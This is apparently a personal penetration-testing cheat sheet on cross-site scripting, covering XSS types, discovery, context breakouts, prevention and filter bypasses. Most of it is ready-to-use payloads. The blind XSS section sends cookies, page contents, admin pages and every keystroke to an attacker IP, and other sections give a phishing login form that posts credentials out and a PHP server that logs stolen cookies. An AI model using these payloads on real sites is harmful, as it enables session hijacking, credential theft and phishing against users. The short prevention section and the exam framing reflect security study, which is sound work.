### What is It:
A client-side vulnerability that executes arbitrary JavaScript code within a target's browser when loaded from a vulnerable source. The JavaScript's source can differ, but typically XSS attacks are exploited by implanting the malicious code within a page that is served to targets.

Three types of XSS:
1. Stored (Persistent) XSS - A type of XSS that is stored on the backend server that is served to all users who access the vulnerable page, most critical type of XSS
2. Reflected (Non-Persistent) XSS - A type of XSS that is processed by the backend server and displayed to the user, but not stored (only affects users presented a link with the malicious code embedded, such as a direct URL or redirect)
3. DOM-Based XSS - A type of XSS that is processed entirely client side by flowing from a Document Object Model (DOM) source to a sink where it is displayed and executed back to the target (delivery is the same as reflected)

### How to Find It
Most certification exams and real engagements will desire manual discovery of XSS to demonstrate comprehension. It doesn't take a lot of skill to run vulnerability scanners like Nessus or Nuclei, and these scanners will often miss vulnerabilities that can only be found with source code or dynamic analysis. 

Here are my personal steps to find XSS:
1. Check for Reflection in Input Fields
2. Find Reflection Context 
#### Test Payloads:

| Payload                                       | Description           |
| --------------------------------------------- | --------------------- |
| xsstest1011                                   | Input Reflection Test |
| `xsstest1011'"></<script>`                    | Canary Test           |
| `#<img src=x onerror=alert(document.domain)>` | DOM XSS Test          |
The above payload for the canary test will expose which parts of the application, if any, are vulnerable to XSS. This includes the specific context of the execution. Be sure to examine the raw HTML results to see which parts are actually reflected without HTML encoding. 

Here's a guide to interpret the results:
 

| HTML Source                                          | Context                             |
| ---------------------------------------------------- | ----------------------------------- |
| Between tags. `<PAYLOAD>`                            | Raw HTML Body                       |
| Between double quotes `value="PAYLOAD"`              | Quoted HTML Attribute               |
| Between single quotes `<script>var x='PAYLOAD'`      | JavaScript String                   |
| Within an `href/src` link, `href=PAYLOAD`            | URL context                         |
| Bare Parentheses `(` after test, `PAYLOAD(`          | Callback Function Name              |
| Within parentheses and quoted, `FUNCTION('PAYLOAD')` | Callback Function Quoted Argument   |
| Within parentheses and unquoted, `FUNCTION(PAYLOAD)` | Callback Function Unquoted Argument |

### How to Exploit it:
To exploit the XSS you want to craft and send a tailored payload based on the identified execution context. Some of these execution contexts include the raw HTML body, HTML attribute, JavaScript context, callback function, and URL source.

Personal Steps for Exploiting XSS:
1. Craft payload based on execution context
2. Confirm execution and modify according to objectives
#### Breakout Payloads:

| Context                             | Payload                                                                                           |
| ----------------------------------- | ------------------------------------------------------------------------------------------------- |
| Raw HTML Body                       | `<svg onload=alert(document.domain)>`                                                             |
| Quoted HTML Attribute               | `" autofocus onfocus=alert(document.domain) x="`                                                  |
| JavaScript String                   | `';alert(document.domain)//`, Break out completely `</script><svg onload=alert(document.domain)>` |
| URL context                         | `javascript:alert(document.domain)`                                                               |
| Callback Function Name              | `?callback=alert(document.domain);//`                                                             |
| Callback Function Quoted Argument   | `');alert(document.domain)//`                                                                     |
| Callback Function Unquoted Argument | `alert(document.domain)`                                                                          |
If execution is confirmed you can customize the payload to extract cookies or browser credentials as needed.

### How to Prevent It:
There are seven key remediations that will patch a large majority of XSS vulnerabilities. They can be split up between the front and back portions of the web application. 

For the front end:
1. Input Validation - restricting user inputs to certain formats and characters
2. Input Sanitization - limiting user inputs with special JavaScript code characters, commonly done using DOMPurify library
3. Avoid Directly Inputting User Inputs into Execution Sinks

For the back end:
1. Input Validation - restricting user inputs to certain formats and characters, often using regex
2. Input Sanitization - limiting user inputs with special JavaScript code characters using backend development functions
3. Output HTML Encoding - encoding special characters that need to be displayed to users in HTML equivalents such that they don't execute code 
4. Server Configuration - configure XSS prevention HTTP headers such as `X-Content-Type-Options=nosniff` and `script-src='self'` that restrict the sources that can be trusted

Additionally, web application firewalls (WAFs) can be valuable defenses when setup in front of web applications to block common payload and evasion techniques.


#### Dalfox Testing Guide

| Command                                                                                                                                                                  | Usage                                                           |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------- |
| `dalfox scan -X HTTP_METHOD -p PARAMETER_NAME (-d DATA) (-H HEADER) (--cookies COOKIES) -r 20 --include-all http(:)//IP:PORT/ --proxy http://127.0.0.1:8080/ -o xss.txt` | General-purpose XSS probing command                             |
| `--inject-marker FUZZ`                                                                                                                                                   | Set FUZZ to anywhere in request data to focus on that parameter |

#### Filter Bypasses

| Payload                                                                                                 | Description                                 |
| ------------------------------------------------------------------------------------------------------- | ------------------------------------------- |
| `<img src=x onerror=alert(1)>`                                                                          | When `<script>` is blocked                  |
| `<svg onload=alert(1)>`                                                                                 | SVG tag bypass                              |
| `<svg/onload=alert(1)>`                                                                                 | No space needed                             |
| `<body onload=alert(1)>`                                                                                | Body tag event                              |
| `<input onfocus=alert(1) autofocus>`                                                                    | Auto-triggering input                       |
| `<details open ontoggle=alert(1)>`                                                                      | Details tag bypass                          |
| `<marquee onstart=alert(1)>`                                                                            | Marquee tag bypass                          |
| `<video src=x onerror=alert(1)>`                                                                        | Video tag                                   |
| `<audio src=x onerror=alert(1)>`                                                                        | Audio tag                                   |
| `<iframe src="javascript:alert(1)">`                                                                    | iframe with javascript URI                  |
| `<a href="javascript:alert(1)">click</a>`                                                               | Anchor tag                                  |
| `<math><mtext><table><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(1) src=1>">` | Nested tag confusion bypass                 |
| `<ScRiPt>alert(1)</ScRiPt>`                                                                             | Case manipulation                           |
| `%3Cscript%3Ealert(1)%3C/script%3E`                                                                     | Encoding payloads (URL encode)              |
| `%253Cscript%253Ealert(1)%253C/script%253E`                                                             | Double URL encoding                         |
| `&#60;script&#62;alert(1)&#60;/script&#62;`                                                             | HTML entity encoding                        |
| `<img src=x onerror=alert(1)>`                                                                          | Event handler without script tag            |
| `<a href="javascript:alert(1)">click</a>`                                                               | Using javascript: URI                       |
| `" onfocus=alert(1) autofocus="` `' onfocus=alert(1) autofocus='`                                       | Breaking out of attribute context           |
| `<svg><script>&#97;&#108;&#101;&#114;&#116;(1)</script></svg>`                                          | Using SVG with encoding                     |
| `<IMG SRC=x onerror=alert(1)>`                                                                          | Bypassing tag blacklist with capitalization |
| `<scr%00ipt>alert(1)</script>`                                                                          | Null byte (older apps)                      |
| `<img src=x onerror=alert`1`>`                                                                          | Using backticks instead of parentheses      |
| `<img src=x onerror=alert(String.fromCharCode(88,83,83))>`                                              | String.fromCharCode to avoid blocked words  |

#### Blind XSS
Blind XSS is a type of XSS that involves extracting information out of band when you can't see the output

| Payload                                                                                  | Description              |
| ---------------------------------------------------------------------------------------- | ------------------------ |
| `<script src=http://IP/></script>`                                                       | Detection Test           |
| `<script>new Image().src='http://IP/?c='+document.cookie</script>`                       | Cookie Steal             |
| `<script>new Image().src='http://IP/?d='+btoa(document.body.innerHTML)</script>`         | Full Page Exfiltration   |
| `<script>new Image().src='http://IP/?u='+encodeURIComponent(document.location)</script>` | Current URL Exfiltration |
| `<script>fetch('http://IP/?c='+document.cookie)</script>`                                | GET cookie steal via fetch |
| ``<script>fetch(`http://IP/?c=${btoa(document.cookie)}`)</script>``                      | Base64-encode so special characters don't break the request |
| `<script>fetch('http://IP/',{method:'POST',mode:'no-cors',body:document.cookie})</script>` | POST exfiltration (large data, stealthier, nothing in URL logs) |
| `<script>navigator.sendBeacon('http://IP/',document.cookie)</script>`                     | Beacon exfiltration, still fires as the page unloads |
| `<script>fetch('/admin').then(r=>r.text()).then(t=>fetch('http://IP/?d='+btoa(t)))</script>` | Read an authenticated internal page, then exfiltrate its contents |
| `<script>document.onkeypress=function(e){fetch('http://IP/?k='+e.key)}</script>`         | Keylogger exfiltrating every keystroke |

Start a listener to check for blind execution.
```bash
python3 -m http.server 80
```

#### XSS Phishing

Use this HTML for creating login phishing pages:
```HTML
<script>
document.write('<h3>Please login to continue</h3><form action=http://IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
</script>
<!--
```

#### XSS to Session Hijacking
Use the below code for conducting session hijacking via cookie stealing:

Test each payload to see which one calls back:
```HTML
<script src=http://IP/1></script>
'><script src=http://IP/2></script>
"><script src=http://IP/3></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//IP");a.send();</script>
<script>$.getScript("http://IP")</script>
```

Host the below two files on local machine instance:

```javascript
//exploit.js
new Image().src='http://IP/index.php?c='+document.cookie;
```

```php
//index.php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP:{$_SERVER['REMOTE_ADDR']} | Cookie:{$cookie}\n");
        fclose($file);
    }
}
?>
```

Start a PHP listener:
```bash
php -S 0.0.0.0:80
```

Inject the below payload based on the one that worked earlier:
```HTML
"><script src=http://IP/exploit.js></script>
```
